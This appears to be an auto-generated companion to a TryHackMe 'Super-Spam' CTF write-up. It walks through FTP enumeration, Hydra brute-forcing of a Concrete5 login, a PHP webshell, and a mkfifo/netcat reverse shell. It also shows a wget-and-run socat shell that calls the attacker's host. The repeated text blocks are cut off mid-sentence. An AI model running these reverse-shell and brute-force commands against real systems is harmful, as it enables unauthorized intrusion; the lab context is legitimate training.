# Super-Spam

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F276AEF2B266B5B1`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/Super-Spam/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Super-Spam/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe Super-Spam room, you'll learn: Inspect packets in WireShark, exploiting file upload vulnerability and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Concept

Welcome to my another writeup! In this TryHackMe Super-Spam room, you'll learn: Inspect packets in WireShark, exploiting file upload vulnerability and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Objective

Reproduce the documented solution for Super-Spam and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- FTP on Port 4019
- FTP on Port 4019 (command 2)
- FTP on Port 4019 (command 3)

## Tools

curl, wget, netcat, socat, python, file, wireshark, john, hydra

## Phases

### enumeration: Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 5 ports are opened: Open Ports | Service 80 | Apache httpd 2.4.29 4012 | OpenSSH 7.6p1 Ubuntu 4019 | vsftpd 3.0.3 5901 | Tight VNC 6001 | X11

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Super-Spam]
└─# export RHOSTS={target_ip} 
                                                                                                           
┌──(root🌸siunam)-[~/ctf/thm/ctf/Super-Spam]
└─# rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt
[...]
PORT     STATE SERVICE REASON         VERSION
80/tcp   open  http    syn-ack ttl 63 Apache httpd 2.4.29
4012/tcp open  ssh     syn-ack ttl 63 OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 866004c0a5364667f5c7240fdfd00314 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCjPfdefRhbpiW/oi5uUVtVRW/pYZcnADODOU4e80iSnuqWfRB5DAXTpzKZNw5JBQGy+4Amwz0DyX/TlYBgXRxPXwFimpBXnc02jpMknSaDzdRnInU8wFcsBQc+GraYz1mMHvRcco2FfIrKurDbyEsBCzwJuk/RKdSq2rcFLhq8QAPoxc9FQcNeUIZrBt53/7+fD7B7NvjjU22+hXZhjt6PLC3LDWcaMvpYCxMYGwKoC9xTs+FtzEFrt6yWzKrXV1iNuKdNyt8vu22bcPl2GrQ9ai9I89DEY4wB3dADP6AfNikbi0QWjdNbW2fhblG9PvKRu9s3IbpVueX2qBfInuAF
|   256 ced2

### analysis: FTP on Port 4019

We can login as anonymous! Let's enumerate what's inside: note.txt: /IDS_logs: /.cap: "I will place this .cap file here as a souvenir to remind me of how I got in..." Let's download the packet capture file SamsNetwork.cap: Then use WireShark to inspect it: Looks like we're dealing with WiFi. In here, I saw a lot of deauth packets, thus this cap file captured different handshake packets. This allows us to crack the WiFi password via aircrack suite. Let's use aircrack-ng to crack the password: Fou

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Super-Spam]
└─# ftp $RHOSTS -P 4019
Connected to {target_ip}.
220 (vsFTPd 3.0.3)
Name ({target_ip}:nam): anonymous
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp>

**Expected:** ftp> ls -lah
229 Entering Extended Passive Mode (|||45160|)
150 Here comes the directory listing.
drwxr-xr-x    4 ftp      ftp          4096 May 30  2021 .
drwxr-xr-x    4 ftp      ftp          4096 May 30  2021 ..
drwxr-xr-x    2 ftp      ftp          4096 May 30  2021 .cap
drwxr-xr-x    2 ftp      ftp          4096 Feb 20  2021 IDS_logs
-rw-r--r--    1 ftp      ftp           526 Feb 20  2021 note.txt
...
ftp> cd IDS_logs
250 Directory successfully changed.
ftp> ls -lah
229 Entering Extended Passive Mode (|||41002|)
150 Here comes the directory listing.
drwxr-xr-x    2 ftp      ftp          4096 Feb 20  2021 .
drwxr-xr-x    4 ftp      ftp          4096 May 30  2021 ..
-rw-r--r--    1 ftp      ftp         14132 Feb 20  2021 12-01-21.req.pcapng
-rw-r--r--    1 ftp      ftp             0 Feb 20  2021 13-01-21-spammed.s
-rw-r--r--    1 ftp      ftp             0 Feb 20  2021 13-01-21-spammed010.s
-rw-r--r--    1 ftp      ftp             0 Feb 20  2021 13-01-21-spammed013.s
-rw-r--r--    1 ftp      ftp             0 Feb 20  2021 13-01-21-spammed01h3.s
-rw-r--r--    1 ftp      ftp             0 Feb 20  2021 13-01-21-spammed01ha.s
-rw-r--r--    1 ftp      ftp             0 Feb 20  2021 1

### analysis: FTP on Port 4019 (command 2)

We can login as anonymous! Let's enumerate what's inside: note.txt: /IDS_logs: /.cap: "I will place this .cap file here as a souvenir to remind me of how I got in..." Let's download the packet capture file SamsNetwork.cap: Then use WireShark to inspect it: Looks like we're dealing with WiFi. In here, I saw a lot of deauth packets, thus this cap file captured different handshake packets. This allows us to crack the WiFi password via aircrack suite. Let's use aircrack-ng to crack the password: Fou

Documented artifact:
ftp> get note.txt

┌──(root🌸siunam)-[~/ctf/thm/ctf/Super-Spam]
└─# cat note.txt             
12th January: Note to self. Our IDS seems to be experiencing high volumes of unusual activity.
We need to contact our security consultants as soon as possible. I fear something bad is going
to happen. -adam

13th January: We've included the wireshark files to log all of the unusual activity. It keeps
occuring during midnight. I am not sure why.. This is very odd... -adam

15th January: I could swear I created a new blog just yesterday. For some reason it is gone... -adam

24th January: Of course it is... - super-spam :)

**Expected:** ftp> ls -lah
229 Entering Extended Passive Mode (|||45160|)
150 Here comes the directory listing.
drwxr-xr-x    4 ftp      ftp          4096 May 30  2021 .
drwxr-xr-x    4 ftp      ftp          4096 May 30  2021 ..
drwxr-xr-x    2 ftp      ftp          4096 May 30  2021 .cap
drwxr-xr-x    2 ftp      ftp          4096 Feb 20  2021 IDS_logs
-rw-r--r--    1 ftp      ftp           526 Feb 20  2021 note.txt
...
ftp> cd IDS_logs
250 Directory successfully changed.
ftp> ls -lah
229 Entering Extended Passive Mode (|||41002|)
150 Here comes the directory listing.
drwxr-xr-x    2 ftp      ftp          4096 Feb 20  2021 .
drwxr-xr-x    4 ftp      ftp          4096 May 30  2021 ..
-rw-r--r--    1 ftp      ftp         14132 Feb 20  2021 12-01-21.req.pcapng
-rw-r--r--    1 ftp      ftp             0 Feb 20  2021 13-01-21-spammed.s
-rw-r--r--    1 ftp      ftp             0 Feb 20  2021 13-01-21-spammed010.s
-rw-r--r--    1 ftp      ftp             0 Feb 20  2021 13-01-21-spammed013.s
-rw-r--r--    1 ftp      ftp             0 Feb 20  2021 13-01-21-spammed01h3.s
-rw-r--r--    1 ftp      ftp             0 Feb 20  2021 13-01-21-spammed01ha.s
-rw-r--r--    1 ftp      ftp             0 Feb 20  2021 1

### analysis: FTP on Port 4019 (command 3)

We can login as anonymous! Let's enumerate what's inside: note.txt: /IDS_logs: /.cap: "I will place this .cap file here as a souvenir to remind me of how I got in..." Let's download the packet capture file SamsNetwork.cap: Then use WireShark to inspect it: Looks like we're dealing with WiFi. In here, I saw a lot of deauth packets, thus this cap file captured different handshake packets. This allows us to crack the WiFi password via aircrack suite. Let's use aircrack-ng to crack the password: Fou

Documented artifact:
ftp> get .quicknote.txt

┌──(root🌸siunam)-[~/ctf/thm/ctf/Super-Spam]
└─# cat .quicknote.txt  
It worked... My evil plan is going smoothly.
 I will place this .cap file here as a souvenir to remind me of how I got in...
 Soon! Very soon!
 My Evil plan of a linux-free galaxy will be complete.
 Long live Windows, the superior operating system!

**Expected:** ftp> ls -lah
229 Entering Extended Passive Mode (|||45160|)
150 Here comes the directory listing.
drwxr-xr-x    4 ftp      ftp          4096 May 30  2021 .
drwxr-xr-x    4 ftp      ftp          4096 May 30  2021 ..
drwxr-xr-x    2 ftp      ftp          4096 May 30  2021 .cap
drwxr-xr-x    2 ftp      ftp          4096 Feb 20  2021 IDS_logs
-rw-r--r--    1 ftp      ftp           526 Feb 20  2021 note.txt
...
ftp> cd IDS_logs
250 Directory successfully changed.
ftp> ls -lah
229 Entering Extended Passive Mode (|||41002|)
150 Here comes the directory listing.
drwxr-xr-x    2 ftp      ftp          4096 Feb 20  2021 .
drwxr-xr-x    4 ftp      ftp          4096 May 30  2021 ..
-rw-r--r--    1 ftp      ftp         14132 Feb 20  2021 12-01-21.req.pcapng
-rw-r--r--    1 ftp      ftp             0 Feb 20  2021 13-01-21-spammed.s
-rw-r--r--    1 ftp      ftp             0 Feb 20  2021 13-01-21-spammed010.s
-rw-r--r--    1 ftp      ftp             0 Feb 20  2021 13-01-21-spammed013.s
-rw-r--r--    1 ftp      ftp             0 Feb 20  2021 13-01-21-spammed01h3.s
-rw-r--r--    1 ftp      ftp             0 Feb 20  2021 13-01-21-spammed01ha.s
-rw-r--r--    1 ftp      ftp             0 Feb 20  2021 1

### analysis: HTTP on Port 80

Adding a new hosts to /etc/hosts: Home page: Hmm... Error? We can also see that the web application is using Concrete5 version 8.5.2. Let's search for public exploits via searchsploit: Hmm... Nothing useful? When I refresh the page, it worked: According to Concrete5 documentation, the login page is in /index.php/login: Not found? Let's view the source page in the home page: It's in /concrete5/! So the login page should be at /concrete5/index.php/login: Yep. Now, we can try to brute force it via

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Super-Spam]
└─# echo "$RHOSTS superspam.thm" >> /etc/hosts

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Super-Spam]
└─# hydra -l 'admin' -P /usr/share/wordlists/rockyou.txt superspam.thm http-post-form "/concrete5/index.php/login/authenticate/concrete:username=^USER^&userpw=^PASS^:Invalid username or password."
[...]

### analysis: HTTP on Port 80 (command 2)

Adding a new hosts to /etc/hosts: Home page: Hmm... Error? We can also see that the web application is using Concrete5 version 8.5.2. Let's search for public exploits via searchsploit: Hmm... Nothing useful? When I refresh the page, it worked: According to Concrete5 documentation, the login page is in /index.php/login: Not found? Let's view the source page in the home page: It's in /concrete5/! So the login page should be at /concrete5/index.php/login: Yep. Now, we can try to brute force it via

Documented artifact:
┌──(root🌸siunam)-[~/…/ctf/Super-Spam/{target_ip}:4019/IDS_logs]
└─# searchsploit Concrete5
-------------------------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                                    |  Path
-------------------------------------------------------------------------------------------------- ---------------------------------
Concrete5 8.5.4 - 'name' Stored XSS                                                               | php/webapps/49721.txt
Concrete5 CMS {target_ip} - Information Disclosure / SQL Injection / Cross-Site Scripting             | php/webapps/37103.txt
Concrete5 CMS {target_ip} - Multiple Vulnerabilities                                                  | php/webapps/26077.txt
Concrete5 CMS {target_ip} - 'index.php?cID' SQL Injection                                             | php/webapps/31735.txt
Concrete5 CMS {

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Super-Spam]
└─# hydra -l 'admin' -P /usr/share/wordlists/rockyou.txt superspam.thm http-post-form "/concrete5/index.php/login/authenticate/concrete:username=^USER^&userpw=^PASS^:Invalid username or password."
[...]

### analysis: HTTP on Port 80 (command 3)

Adding a new hosts to /etc/hosts: Home page: Hmm... Error? We can also see that the web application is using Concrete5 version 8.5.2. Let's search for public exploits via searchsploit: Hmm... Nothing useful? When I refresh the page, it worked: According to Concrete5 documentation, the login page is in /index.php/login: Not found? Let's view the source page in the home page: It's in /concrete5/! So the login page should be at /concrete5/index.php/login: Yep. Now, we can try to brute force it via

Documented artifact:

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Super-Spam]
└─# hydra -l 'admin' -P /usr/share/wordlists/rockyou.txt superspam.thm http-post-form "/concrete5/index.php/login/authenticate/concrete:username=^USER^&userpw=^PASS^:Invalid username or password."
[...]

### exploitation: Initial Foothold

After poking around the website, I found something in the blog page: Found admin username: Adam_Admin Found username: Adam_Admin, Benjamin_Blogger, Donald_Dump, Lucy_Loser Armed with new information, we can try to login as an administrator user with the password that we've cracked in the FTP server's pcap files. Nice, user Donald_Dump worked! We're an administrator in this CMS (Content Management System)! After googling a little bit, I found this blog, which talks about this version of Concrete5

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Super-Spam]
└─# curl http://superspam.thm/concrete5/application/files/2116/7273/2440/webshell.php --get --data-urlencode "cmd=id"
uid=33(www-data) gid=33(www-data) groups=33(www-data)
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Super-Spam]
└─# nc -lnvp 443     
listening on [any] 443 ...
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Super-Spam]
└─# nc -lnvp 443     
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 55538
bash: cannot set terminal process group (874): Inappropriate ioctl for device
bash: no job control in this shell
 mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:bd:9c:9e:5e:1b b

### exploitation: Initial Foothold (command 2)

After poking around the website, I found something in the blog page: Found admin username: Adam_Admin Found username: Adam_Admin, Benjamin_Blogger, Donald_Dump, Lucy_Loser Armed with new information, we can try to login as an administrator user with the password that we've cracked in the FTP server's pcap files. Nice, user Donald_Dump worked! We're an administrator in this CMS (Content Management System)! After googling a little bit, I found this blog, which talks about this version of Concrete5

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Super-Spam]
└─# curl http://superspam.thm/concrete5/application/files/2116/7273/2440/webshell.php --get --data-urlencode "cmd=rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc {target_ip} 443 >/tmp/f"

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Super-Spam]
└─# curl http://superspam.thm/concrete5/application/files/2116/7273/2440/webshell.php --get --data-urlencode "cmd=id"
uid=33(www-data) gid=33(www-data) groups=33(www-data)
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Super-Spam]
└─# nc -lnvp 443     
listening on [any] 443 ...
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Super-Spam]
└─# nc -lnvp 443     
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 55538
bash: cannot set terminal process group (874): Inappropriate ioctl for device
bash: no job control in this shell
 mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:bd:9c:9e:5e:1b b

### exploitation: Initial Foothold (command 3)

After poking around the website, I found something in the blog page: Found admin username: Adam_Admin Found username: Adam_Admin, Benjamin_Blogger, Donald_Dump, Lucy_Loser Armed with new information, we can try to login as an administrator user with the password that we've cracked in the FTP server's pcap files. Nice, user Donald_Dump worked! We're an administrator in this CMS (Content Management System)! After googling a little bit, I found this blog, which talks about this version of Concrete5

Documented artifact:
┌──(root🌸siunam)-[/opt/static-binaries/binaries/linux/x86_64]
└─# python3 -m http.server 80                                           
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...

┌──(root🌸siunam)-[~/ctf/thm/ctf/Super-Spam]
└─# socat -d -d file:`tty`,raw,echo=0 TCP-LISTEN:4444
2023/01/03 03:00:53 socat[83129] N opening character device "/dev/pts/2" for reading and writing
2023/01/03 03:00:53 socat[83129] N listening on AF=2 0.0.0.0:4444

<w/html/concrete5/application/files/2116/7273/2440$ wget http://{target_ip}/socat -O /tmp/socat;chmod +x /tmp/socat;/tmp/socat TCP:{target_ip}:4444 EXEC:'/bin/bash',pty,stderr,setsid,sigint,san

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Super-Spam]
└─# curl http://superspam.thm/concrete5/application/files/2116/7273/2440/webshell.php --get --data-urlencode "cmd=id"
uid=33(www-data) gid=33(www-data) groups=33(www-data)
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Super-Spam]
└─# nc -lnvp 443     
listening on [any] 443 ...
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Super-Spam]
└─# nc -lnvp 443     
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 55538
bash: cannot set terminal process group (874): Inappropriate ioctl for device
bash: no job control in this shell
 mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:bd:9c:9e:5e:1b b

### exfiltration: www-data to donalddump

Let's do some basic enumerations! SUID binaries: Nothing weird. Sudo permission: Need a password. Capability: Check /etc/passwd and /etc/shadow file permission: Find system users: Found system user: super-spam, lucy_loser, benjamin_blogger, donalddump Check cronjobs: Check /opt, /mnt, /dev/shm: Check kernel version: Armed with above information, the /home directory looks interesting: /homebenjamin_blogger/: Nothing. /home/lucy_loser/: /home/lucy_loser/.MessagesBackupToGalactic/xored.py: We'll de

Documented artifact:
www-data@super-spam:/var/www/html/concrete5/application/files/2116/7273/2440$ find / -perm -4000 2>/dev/null
/usr/local/bin/sudo
/usr/lib/x86_64-linux-gnu/lxc/lxc-user-nic
/usr/lib/policykit-1/polkit-agent-helper-1
/usr/lib/eject/dmcrypt-get-device
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/openssh/ssh-keysign
/usr/bin/chsh
/usr/bin/pkexec
/usr/bin/newuidmap
/usr/bin/newgrp
/usr/bin/passwd
/usr/bin/sudo
/usr/bin/gpasswd
/usr/bin/chfn
/usr/bin/traceroute6.iputils
/usr/bin/newgidmap
/usr/bin/at
/bin/fusermount
/bin/ping
/bin/mount
/bin/su
/bin/umount

**Expected:** www-data@super-spam:/var/www/html/concrete5/application/files/2116/7273/2440$ cat /etc/passwd | grep '/bin/bash'
root:x:0:0:root:/root:/bin/bash
super-spam:x:1000:1004:,,,:/home/super-spam:/bin/bash
lucy_loser:x:1001:1005:,,,:/home/lucy_loser:/bin/bash
benjamin_blogger:x:1002:1006:,,,:/home/benjamin_blogger:/bin/bash
donalddump:x:1003:1007:,,,:/home/donalddump:/bin/bash
...
www-data@super-spam:/var/www/html/concrete5/application/files/2116/7273/2440$ ls -lah /home
total 28K
drwxr-xr-x  7 root             root             4.0K Feb 20  2021 .
drwxr-xr-x 22 root             root             4.0K Apr  9  2021 ..
drwxr-xr-x  2 benjamin_blogger benjamin_blogger 4.0K Apr  9  2021 benjamin_blogger
drw-rw----  6 donalddump       donalddump       4.0K Apr  9  2021 donalddump
drwxr-xr-x  7 lucy_loser       lucy_loser       4.0K Apr  9  2021 lucy_loser
drwxr-xr-x  5 root             root             4.0K May 30  2021 personal
drwxr-xr-x  4 super-spam       super-spam       4.0K Apr  9  2021 super-spam
...
www-data@super-spam:/var/www/html/concrete5/application/files/2116/7273/2440$ ls -lah /opt
total 8.0K
drwxr-xr-x  2 root root 4.0K Apr 26  2018 .
drwxr-xr-x 22 root root 4.0K Apr  9  2021 ..

### exfiltration: www-data to donalddump (command 2)

Let's do some basic enumerations! SUID binaries: Nothing weird. Sudo permission: Need a password. Capability: Check /etc/passwd and /etc/shadow file permission: Find system users: Found system user: super-spam, lucy_loser, benjamin_blogger, donalddump Check cronjobs: Check /opt, /mnt, /dev/shm: Check kernel version: Armed with above information, the /home directory looks interesting: /homebenjamin_blogger/: Nothing. /home/lucy_loser/: /home/lucy_loser/.MessagesBackupToGalactic/xored.py: We'll de

Documented artifact:
www-data@super-spam:/var/www/html/concrete5/application/files/2116/7273/2440$ sudo -l

We trust you have received the usual lecture from the local System
Administrator. It usually boils down to these three things:

    #1) Respect the privacy of others.
    #2) Think before you type.
    #3) With great power comes great responsibility.

Password: 
<REDACTED_SECRET> a password is required

**Expected:** www-data@super-spam:/var/www/html/concrete5/application/files/2116/7273/2440$ cat /etc/passwd | grep '/bin/bash'
root:x:0:0:root:/root:/bin/bash
super-spam:x:1000:1004:,,,:/home/super-spam:/bin/bash
lucy_loser:x:1001:1005:,,,:/home/lucy_loser:/bin/bash
benjamin_blogger:x:1002:1006:,,,:/home/benjamin_blogger:/bin/bash
donalddump:x:1003:1007:,,,:/home/donalddump:/bin/bash
...
www-data@super-spam:/var/www/html/concrete5/application/files/2116/7273/2440$ ls -lah /home
total 28K
drwxr-xr-x  7 root             root             4.0K Feb 20  2021 .
drwxr-xr-x 22 root             root             4.0K Apr  9  2021 ..
drwxr-xr-x  2 benjamin_blogger benjamin_blogger 4.0K Apr  9  2021 benjamin_blogger
drw-rw----  6 donalddump       donalddump       4.0K Apr  9  2021 donalddump
drwxr-xr-x  7 lucy_loser       lucy_loser       4.0K Apr  9  2021 lucy_loser
drwxr-xr-x  5 root             root             4.0K May 30  2021 personal
drwxr-xr-x  4 super-spam       super-spam       4.0K Apr  9  2021 super-spam
...
www-data@super-spam:/var/www/html/concrete5/application/files/2116/7273/2440$ ls -lah /opt
total 8.0K
drwxr-xr-x  2 root root 4.0K Apr 26  2018 .
drwxr-xr-x 22 root root 4.0K Apr  9  2021 ..

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/Super-Spam/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Super-Spam/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
